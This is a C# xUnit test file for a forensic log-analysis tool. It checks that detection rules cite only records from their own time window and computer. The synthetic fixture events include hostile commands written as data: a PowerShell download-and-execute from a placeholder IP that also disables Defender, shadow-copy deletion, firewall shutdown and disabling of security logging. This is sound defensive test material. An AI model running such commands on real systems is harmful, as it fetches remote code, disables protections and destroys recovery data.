using LogAnalyzer.Dfir.Analysis;
using LogAnalyzer.Dfir.Model;
using LogAnalyzer.Dfir.Tests.Demo;
using Xunit;

namespace LogAnalyzer.Dfir.Tests;

/// <summary>
/// Review R16B, 1 and 2: a finding cites only what belongs to it. A cited record from outside the window of its finding makes the program call the finding „contrazisă” (Checks.Temporal), so a
/// true finding leaves „Ce trebuie explicat”; one of another computer gives the finding a person who was never there. Checked for every rule at once, on the demonstration and on generated
/// cases: the same acts again days apart, two computers, two accounts.
/// </summary>
public sealed class CorrelationCitesItsOwnRecordsTests(DemoFixture demo) : IClassFixture<DemoFixture>
{
    private static readonly DateTime T0 = new(2026, 10, 1, 10, 0, 0, DateTimeKind.Utc);
    /// <summary>The slack of the verification (VerificationOptions.WindowTolerance).</summary>
    private static readonly TimeSpan Slack = TimeSpan.FromSeconds(2);
    private static int _row = 100_000;

    /// <summary>Rules whose fact is spread over several computers by its nature: they leave the computer of the finding empty.</summary>
    private static readonly Dictionary<string, string> OverStations = new(StringComparer.Ordinal)
    {
        ["CRED-BRUTEFORCE"] = "aceeași adresă încearcă parole pe mai multe calculatoare", ["CRED-SPRAY"] = "la fel, cu mai multe conturi",
        ["EXEC-USERPATH"] = "rezumatul programelor pentru care nu există altă constatare", ["INCIDENT-CHAIN"] = "pașii sunt spuși cu numele calculatorului fiecăruia",
        ["RDP-SESSIONS"] = "spune stația fiecărei sesiuni", ["LOG-TAMPER"] = "o constatare pentru caz; propoziția despre nume spune sub ce nume s-a șters",
        ["REMOTE-TOOL-EXECUTED"] = "o constatare pentru fiecare unealtă din caz; regula leagă între ele numai înregistrările unei stații", ["REMOTE-TOOL-PRESENT"] = "la fel", ["REMOTE-TOOL-LISTED"] = "la fel",
        ["ACCOUNT-CREATED"] = "un cont de domeniu se creează pe controler", ["ACCOUNT-CREATED-THEN-USED"] = "un cont de domeniu se creează pe controler și se folosește pe stații",
        ["ACCOUNT-ADDED-PRIVILEGED-GROUP"] = "la fel", ["KERBEROAST-RC4"] = "biletele unui cont pot fi scrise de două controlere", ["ASREP-ROAST"] = "la fel",
    };

    private static TimelineEvent E(string host, string source, double minute, string id = "", string provider = "", string path = "", string process = "", string user = "", params (string K, string V)[] f)
    {
        var e = new TimelineEvent
        {
            Time = Timestamp.FromUtc(T0.AddMinutes(minute), "", "test"), Source = source, EventId = id, Provider = provider, Path = path, Process = process, User = user, Summary = "s",
            // as the parsers do: only an event of a log names its computer
            Host = source.StartsWith("EventLog:", StringComparison.Ordinal) ? host : "", EvidenceId = "EV-" + host, Locator = $"row={Interlocked.Increment(ref _row)}",
        };
        foreach (var (k, v) in f) e.Fields[k] = v;
        return e;
    }

    private static TimelineEvent Log(string host, string channel, int id, double minute, string provider = "", string user = "", string path = "", params (string K, string V)[] f) =>
        E(host, "EventLog:" + channel, minute, id.ToString(), provider, path, path[(path.LastIndexOf('\\') + 1)..], user, f);

    private static TimelineEvent Start(string host, string user, double minute, string path, string command = "", string logon = "0x5", int pid = 4000) =>
        Log(host, "Security", 4688, minute, "Microsoft-Windows-Security-Auditing", user, path,
            ("NewProcessName", path), ("CommandLine", command), ("SubjectUserName", user), ("SubjectLogonId", logon), ("NewProcessId", $"0x{pid:x}"), ("ParentProcessName", @"C:\Windows\explorer.exe"));

    private static TimelineEvent Prefetch(string host, double minute, string name, string hash, params string[] files) =>
        E(host, "Prefetch", minute, process: name, f: [("PrefetchHash", hash), ("RunCount", "3"), ("ReferencedFiles", string.Join("|", files))]);

    /// <summary>One day of acts on one computer, by one account: a record for each rule that can be written shortly.</summary>
    private static IEnumerable<TimelineEvent> Day(string host, string user, double at, int n = 0)
    {
        string home = @"C:\Users\" + user, volume = @"\VOLUME{01}\USERS\" + user.ToUpperInvariant();
        string setup = home + @"\Downloads\Tool_302044\setup.exe";
        yield return E(host, "BrowserDownload", at, path: home + @"\Downloads\Tool_302044.zip", process: "Tool_302044.zip", f: [("State", "complete"), ("ReceivedBytes", "7000"), ("TabUrl", "https://descarcari.example/x")]);
        yield return Prefetch(host, at + 2, "WSCRIPT.EXE", "B" + host, @"\VOLUME{01}\WINDOWS\SYSTEM32\WSCRIPT.EXE", volume + @"\APPDATA\LOCAL\TEMP\X.VBS");
        yield return Prefetch(host, at + 5, "SETUP.EXE", "A" + host, volume + @"\DOWNLOADS\TOOL_302044\SETUP.EXE");
        yield return Prefetch(host, at + 25, "ALTUL.EXE", "C" + host, volume + @"\DOWNLOADS\TOOL_302044\ALTUL.EXE");
        yield return Prefetch(host, at + 24, "FACTURA.PDF.EXE", "D" + host, volume + @"\DOWNLOADS\FACTURA.PDF.EXE");
        yield return Start(host, user, at + 5, setup, setup + " /quiet", pid: 4001 + n);
        yield return Start(host, user, at + 24, home + @"\Downloads\factura.pdf.exe");
        yield return E(host, "BAM", at + 26, path: home + @"\AppData\Roaming\sinc\sinc.exe", process: "sinc.exe", user: user);
        yield return E(host, "Amcache", at + 26, path: home + @"\AppData\Roaming\alt\alt.exe", process: "alt.exe");
        yield return E(host, "SRUM", at + 30, path: @"\device\harddiskvolume3\windows\microsoft.net\framework\v4.0.30319\msbuild.exe", f: [("BytesSent", "900000"), ("BytesRecvd", "900000")]);
        yield return E(host, "SRUM", at + 90, path: @"\device\harddiskvolume3\windows\microsoft.net\framework\v4.0.30319\msbuild.exe", f: [("BytesSent", "2900000"), ("BytesRecvd", "900000")]);
        yield return Prefetch(host, at + 20, "MSBUILD.EXE", "E" + host, @"\VOLUME{01}\WINDOWS\MICROSOFT.NET\FRAMEWORK\V4.0.30319\MSBUILD.EXE");
        yield return E(host, "SRUM", at + 60, path: @"\device\harddiskvolume3\users\" + user + @"\downloads\tool_302044\setup.exe", f: [("BytesSent", "9000000"), ("BytesRecvd", "1000")]);
        const string defender = "Microsoft-Windows-Windows Defender/Operational";
        yield return Log(host, defender, 1116, at + 6, "Microsoft-Windows-Windows Defender", f: [("Threat Name", "Trojan:Win32/Proba"), ("Path", "file:_" + setup), ("Action Name", "Quarantine")]);
        yield return Log(host, defender, 5001, at + 7, "Microsoft-Windows-Windows Defender");
        for (int i = 0; i < 25; i++) yield return Log(host, "Security", 4625, at + 10 + i / 30.0, f: [("TargetUserName", "ana"), ("IpAddress", "203.0.113.5"), ("LogonType", "3")]);
        for (int i = 0; i < 25; i++) yield return Log(host, "Security", 4625, at + 12 + i / 30.0, f: [("TargetUserName", "cont" + i), ("IpAddress", "203.0.113.6"), ("LogonType", "3")]);
        yield return Log(host, "Security", 4624, at + 14, f: [("TargetUserName", user), ("TargetDomainName", "LAB"), ("IpAddress", "203.0.113.7"), ("LogonType", "10")]);
        yield return Log(host, "Security", 4624, at + 15, f: [("TargetUserName", user), ("TargetDomainName", "LAB"), ("IpAddress", "10.0.0.5"), ("LogonType", "10")]);
        yield return Log(host, "System", 7045, at + 16, "Service Control Manager", f: [("ServiceName", "Actualizare"), ("ImagePath", @"C:\Users\Public\svc.exe"), ("AccountName", "LocalSystem")]);
        yield return Log(host, "Security", 4698, at + 17, user: user, f: [("TaskName", @"\Curatare"), ("SubjectUserName", user), ("TaskContent", @"<Command>C:\Users\Public\a.vbs</Command>")]);
        yield return Log(host, "Microsoft-Windows-TaskScheduler/Operational", 200, at + 18, f: [("TaskName", @"\Curatare"), ("ActionName", @"C:\Users\Public\a.vbs")]);
        yield return Log(host, "Security", 1102, at + 19, f: [("SubjectUserName", user)]);
        yield return Log(host, "Microsoft-Windows-PowerShell/Operational", 4104, at + 19.5, user: user, f: [("ScriptBlockText", "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1'); Set-MpPreference -DisableRealtimeMonitoring $true"), ("ScriptBlockId", $"{host}{at}"), ("MessageNumber", "1"), ("MessageTotal", "1")]);
        yield return Start(host, user, at + 20, @"C:\Windows\System32\vssadmin.exe", "vssadmin delete shadows /all /quiet");
        yield return Log(host, "System", 33, at + 21, "volsnap");
        yield return Log(host, "System", 33, at - 300, "volsnap");
        yield return Start(host, user, at + 22, @"C:\Windows\System32\netsh.exe", "netsh advfirewall set allprofiles state off");
        yield return Start(host, user, at + 22.2, @"C:\Windows\System32\wevtutil.exe", "wevtutil sl Security /e:false");
        foreach (var (k, command) in new[] { "whoami /all", "net group \"Domain Admins\" /domain", "nltest /dclist:", "systeminfo" }.Index())
            yield return Start(host, user, at + 23 + k / 10.0, @"C:\Windows\System32\" + command.Split(' ')[0] + ".exe", command);
        yield return Log(host, "Security", 4624, at + 27.9, f: [("TargetUserName", user), ("TargetDomainName", "LAB"), ("IpAddress", "10.0.0.8"), ("LogonType", "3"), ("TargetLogonId", "0xabc")]);
        yield return Start(host, user, at + 28, @"C:\Windows\System32\wsmprovhost.exe", "wsmprovhost.exe -Embedding", "0xabc");
        yield return Log(host, "Security", 5145, at + 31, f: [("ShareName", @"\\*\ADMIN$"), ("RelativeTargetName", "PSEXESVC.exe"), ("SubjectUserName", user), ("SubjectDomainName", "LAB"), ("IpAddress", "10.0.0.8")]);
        yield return Log(host, "System", 7045, at + 32, "Service Control Manager", f: [("ServiceName", "PSEXESVC"), ("ImagePath", @"%SystemRoot%\PSEXESVC.exe"), ("AccountName", "LocalSystem")]);
        yield return Start(host, "SYSTEM", at + 32.5, @"C:\Windows\PSEXESVC.exe");
        yield return Log(host, "OpenSSH/Operational", 4, at + 33, "OpenSSH", f: [("payload", $"Accepted password for {user} from 10.0.0.9 port 50000 ssh2")]);
        yield return Log(host, "System", 7036, at + 34, "Service Control Manager", f: [("param1", "Sysmon64"), ("param2", "stopped")]);
        yield return Log(host, "Security", 4738, at + 34.5, f: [("TargetUserName", "nou"), ("TargetSid", ""), ("SubjectUserName", user)]);
        yield return Log(host, "Security", 4720, at + 35, f: [("TargetUserName", "nou"), ("TargetDomainName", host), ("SubjectUserName", user), ("SubjectDomainName", "LAB")]);
        yield return Log(host, "Security", 4738, at + 35.5, f: [("TargetUserName", "nou"), ("SubjectUserName", user)]);
        yield return Log(host, "Security", 4732, at + 36, f: [("TargetUserName", "Administrators"), ("TargetSid", "S-1-5-32-544"), ("MemberName", "CN=nou,DC=lab"), ("SubjectUserName", user)]);
        yield return Log(host, "Security", 4648, at + 37, f: [("TargetUserName", "nou"), ("SubjectUserName", user)]);
        yield return Log(host, "Microsoft-Windows-Sysmon/Operational", 22, at + 38, "Microsoft-Windows-Sysmon", f: [("QueryName", $"rar{host}.example"), ("Image", setup)]);
        yield return Prefetch(host, at + 39, "ANYDESK.EXE", "F" + host, @"\VOLUME{01}\PROGRAM FILES\ANYDESK\ANYDESK.EXE");
        yield return Start(host, user, at + 39, @"C:\Program Files\AnyDesk\AnyDesk.exe");
        for (int i = 0; i < 8; i++) yield return Log(host, "Security", 4769, at + 40 + i / 10.0, f: [("TargetUserName", user + "@LAB"), ("ServiceName", "svc" + i), ("TicketEncryptionType", "0x17"), ("Status", "0x0"), ("IpAddress", "::ffff:10.0.0.8")]);
        yield return E(host, "RunKey", at + 41, path: @"C:\Users\Public\svc.exe", process: "svc.exe", f: [("ValueName", "Actualizare")]);
        yield return E(host, "IFEO", at + 41, path: @"C:\Users\Public\d.exe", process: "d.exe", f: [("Target", "sethc.exe")]);
        yield return Log(host, "Microsoft-Windows-Windows Firewall With Advanced Security/Firewall", 2097, at + 42, f: [("ApplicationPath", @"C:\Users\Public\svc.exe"), ("Action", "3"), ("Direction", "1"), ("RuleName", "x")]);
    }

    private static List<TimelineEvent> InTime(params IEnumerable<TimelineEvent>[] of) => [.. of.SelectMany(x => x).OrderBy(e => e.Time.Utc ?? DateTimeOffset.MaxValue)];

    /// <summary>The rules in the order of the pipeline.</summary>
    private static List<Finding> Rules(IReadOnlyList<TimelineEvent> events)
    {
        int n = 0;
        var found = Correlation.Run(events);
        found.AddRange(Wp11Rules.Run(events, found.ToList(), () => $"W-{++n:D4}"));
        found.AddRange(Wp14Rules.Run(events, () => $"M-{++n:D4}", new Wp14Input()));
        return found;
    }

    private static List<TimelineEvent> Cited(Finding f, IReadOnlyList<TimelineEvent> events) =>
        [.. f.SupportingEvidence.Select(r => events.FirstOrDefault(e => e.EvidenceId == r.EvidenceId && e.Locator == r.Locator)).OfType<TimelineEvent>()];

    private static IEnumerable<string> Wrong(IEnumerable<Finding> findings, IReadOnlyList<TimelineEvent> events)
    {
        var rows = events.GroupBy(e => (e.EvidenceId, e.Locator)).ToDictionary(g => g.Key, g => g.First());
        foreach (var f in findings)
        {
            var cited = f.SupportingEvidence.Select(r => rows.GetValueOrDefault((r.EvidenceId, r.Locator))).OfType<TimelineEvent>().ToList();
            foreach (var e in cited.Where(e => e.Time.Utc < f.FirstSeenUtc - Slack || e.Time.Utc > f.LastSeenUtc + Slack))
                yield return $"{f.RuleId} [{f.FirstSeenUtc:MM-dd HH:mm:ss} … {f.LastSeenUtc:MM-dd HH:mm:ss}] citează {e.Source} {e.EventId} de la {e.Time.Utc:MM-dd HH:mm:ss}";
            var hosts = cited.Select(e => e.Source == "JumpList" ? "" : e.Host).Where(h => h.Length > 0).Distinct(StringComparer.OrdinalIgnoreCase).ToList();
            if (f.Host.Length > 0 ? hosts.Exists(h => !h.Equals(f.Host, StringComparison.OrdinalIgnoreCase)) : hosts.Count > 1 && !OverStations.ContainsKey(f.RuleId))
                yield return $"{f.RuleId} (stația „{f.Host}”) citează înregistrări de pe {string.Join(", ", hosts)}";
        }
    }

    [Fact]
    public void Every_rule_cites_only_records_of_its_window_and_of_its_computer()
    {
        var cases = new Dictionary<string, List<TimelineEvent>>
        {
            ["demonstrația"] = [.. demo.Result.Timeline],
            ["o zi"] = InTime(Day("PC1", "ana", 0)),
            ["aceleași acte la zile distanță"] = InTime(Day("PC1", "ana", -2880, 1), Day("PC1", "ana", -1440, 2), Day("PC1", "ana", 0), Day("PC1", "ana", 1800, 3)),
            ["două calculatoare, două conturi"] = InTime(Day("PC1", "ana", 0), Day("PC2", "mihai", -4320, 1), Day("PC2", "mihai", 3)),
            ["două calculatoare, același cont"] = InTime(Day("PC1", "ana", 0), Day("PC1", "ana", -1440, 1), Day("PC2", "ana", 1), Day("PC2", "ana", -4320, 1)),
        };
        var wrong = new List<string>();
        var rules = new HashSet<string>(StringComparer.Ordinal);
        foreach (var (name, events) in cases)
        {
            var found = Rules(events);
            rules.UnionWith(found.Select(f => f.RuleId));
            wrong.AddRange(Wrong(found, events).Distinct().Select(w => $"{name}: {w}"));
        }
        wrong.AddRange(Wrong(demo.Result.Findings, demo.Result.Timeline).Select(w => "raportul demonstrației: " + w));
        Assert.True(wrong.Count == 0, string.Join("\n", wrong));
        Assert.True(rules.Count >= 40, $"{rules.Count}: {string.Join(" ", rules.Order(StringComparer.Ordinal))}");
    }

    // ---- the two proven cases of the review ----

    private static readonly string Sinc = @"\VOLUME{01}\USERS\U\APPDATA\ROAMING\SINC\SINC.EXE", SincPath = @"C:\Users\U\AppData\Roaming\Sinc\sinc.exe";
    private static TimelineEvent[] Script(string host, double minute) => [Prefetch(host, minute, "WSCRIPT.EXE", "W", @"\VOLUME{01}\WINDOWS\SYSTEM32\WSCRIPT.EXE", @"\VOLUME{01}\USERS\U\APPDATA\LOCAL\TEMP\X.VBS")];

    [Fact]
    public void A_program_started_on_other_days_too_cites_only_the_start_beside_the_serious_finding()
    {
        var events = InTime([Prefetch("PC1", 0, "SINC.EXE", "S", Sinc)], Script("PC1", 2), [Start("PC1", "ana", -2880, SincPath), Start("PC1", "ana", -1440, SincPath), Start("PC1", "ana", 0, SincPath)]);
        var f = Assert.Single(Correlation.Run(events), x => x.RuleId == "EXEC-USERPATH-CORRELATED");
        Assert.Empty(Wrong([f], events));
        Assert.Equal("ana", f.User);
        Assert.Equal(T0, Assert.Single(Cited(f, events), e => e.EventId == "4688").Time.Utc!.Value.UtcDateTime);
    }

    [Theory]
    [InlineData(-4320)]
    [InlineData(0)]
    [InlineData(1)]
    public void A_person_of_another_computer_is_never_the_user_of_the_program(double minute)
    {
        // the Prefetch file does not name its computer: with two in the case nobody can say that the start is its own
        var events = InTime([Prefetch("PC1", 0, "SINC.EXE", "S", Sinc)], Script("PC1", 2), [Start("PC2", "mihai", minute, SincPath), Start("PC1", "ana", 5, @"C:\Windows\System32\notepad.exe")]);
        var f = Assert.Single(Correlation.Run(events), x => x.RuleId == "EXEC-USERPATH-CORRELATED");
        Assert.Equal("", f.User);
        Assert.DoesNotContain(Cited(f, events), e => e.EventId == "4688");
        Assert.DoesNotContain("mihai", f.PlainWhat + f.Description + f.Title);
    }

    /// <summary>A computer installed as WIN-PROBA and then named PC1 is one computer; when WIN-PROBA still writes after that, it is another one.</summary>
    [Theory]
    [InlineData(-5000, "ana")]
    [InlineData(-60, "")]
    public void A_renamed_computer_is_one_computer(double lastWithTheOldName, string user)
    {
        var events = InTime([Prefetch("PC1", 0, "SINC.EXE", "S", Sinc)], Script("PC1", 2), [Start("PC1", "ana", 0, SincPath), Log("PC1", "System", 6011, -4000, "EventLog", f: [("Data0", "WIN-PROBA"), ("Data1", "PC1")]),
            Start("WIN-PROBA", "ion", -6000, @"C:\Windows\System32\notepad.exe"), Start("WIN-PROBA", "ion", lastWithTheOldName, @"C:\Windows\System32\notepad.exe")]);
        Assert.Equal(user, Assert.Single(Correlation.Run(events), x => x.RuleId == "EXEC-USERPATH-CORRELATED").User);
    }

    /// <summary>The threat of the brief: whoever starts the program again a day later must not hide the first run.</summary>
    [Fact]
    public void A_later_run_does_not_hide_the_run_beside_the_serious_finding()
    {
        var events = InTime([Prefetch("PC1", 0, "SINC.EXE", "S", Sinc), Prefetch("PC1", 1440 + 600, "SINC.EXE", "S", Sinc)], Script("PC1", 2));
        var f = Assert.Single(Correlation.Run(events), x => x.RuleId == "EXEC-USERPATH-CORRELATED");
        Assert.Empty(Wrong([f], events));
        Assert.Contains(Cited(f, events), e => e.Process == "SINC.EXE" && e.Time.Utc!.Value.UtcDateTime == T0);
    }

    [Fact]
    public void A_download_with_two_programs_ends_with_the_last_cited_one()
    {
        var events = InTime([
            E("PC1", "BrowserDownload", 0, path: @"C:\Users\U\Downloads\pachet.zip", process: "pachet.zip", f: [("State", "complete"), ("ReceivedBytes", "10")]),
            Prefetch("PC1", 3, "UNU.EXE", "1", @"\VOLUME{01}\USERS\U\DOWNLOADS\PACHET\UNU.EXE"), Prefetch("PC1", 23, "DOI.EXE", "2", @"\VOLUME{01}\USERS\U\DOWNLOADS\PACHET\DOI.EXE")]);
        var f = Assert.Single(Correlation.Run(events), x => x.RuleId == "DOWNLOAD-THEN-EXEC");
        Assert.Empty(Wrong([f], events));
        Assert.Equal((T0, T0.AddMinutes(23)), (f.FirstSeenUtc!.Value.UtcDateTime, f.LastSeenUtc!.Value.UtcDateTime));
        Assert.Contains("„UNU.EXE” (și încă un program)", f.PlainWhat);
    }

    /// <summary>R16B, 6: a download that was stopped left nothing to run, so the program beside it did not come from it.</summary>
    [Theory]
    [InlineData("complete", "10", 1)]
    [InlineData("", "", 1)]
    [InlineData("cancelled", "10", 0)]
    [InlineData("interrupted", "10", 0)]
    [InlineData("in_progress", "10", 0)]
    [InlineData("complete", "0", 0)]
    public void Only_a_finished_download_is_followed_by_its_program(string state, string received, int expected)
    {
        var events = InTime([
            E("PC1", "BrowserDownload", 0, path: @"C:\Users\U\Downloads\pachet.zip", process: "pachet.zip", f: [("State", state), ("ReceivedBytes", received)]),
            Prefetch("PC1", 3, "UNU.EXE", "1", @"\VOLUME{01}\USERS\U\DOWNLOADS\PACHET\UNU.EXE")]);
        Assert.Equal(expected, Correlation.Run(events).Count(x => x.RuleId == "DOWNLOAD-THEN-EXEC"));
    }

    /// <summary>R16B, 5: the header of a Prefetch file keeps 29 characters of the name.</summary>
    [Fact]
    public void A_long_program_name_that_Prefetch_cuts_is_read_from_the_files_it_loaded()
    {
        const string name = "FACTURA_NOIEMBRIE_2026_SCANATA.PDF.EXE";
        var run = Prefetch("PC1", 0, name[..29], "L", @"\VOLUME{01}\WINDOWS\SYSTEM32\NTDLL.DLL", @"\VOLUME{01}\USERS\U\DOWNLOADS\FACTURA_NOIEMBRIE_2026_SCANATA.PDF", @"\VOLUME{01}\USERS\U\DOWNLOADS\" + name);
        var found = Rules(InTime([run], Script("PC1", 2)));
        var disguised = Assert.Single(found, f => f.RuleId == "EXEC-DISGUISED-NAME");
        Assert.Equal((Severity.High, name), (disguised.Severity, disguised.Process));
        Assert.Equal(name, Assert.Single(found, f => f.RuleId == "EXEC-USERPATH-CORRELATED").Process);
    }

    [Fact]
    public void A_short_program_name_is_compared_whole() =>
        Assert.Null(Wp14Rules.PrefetchProgram(Prefetch("PC1", 0, "SCURT.EXE", "M", @"\VOLUME{01}\USERS\U\DOWNLOADS\SCURT.EXE.BAK.EXE")));
}
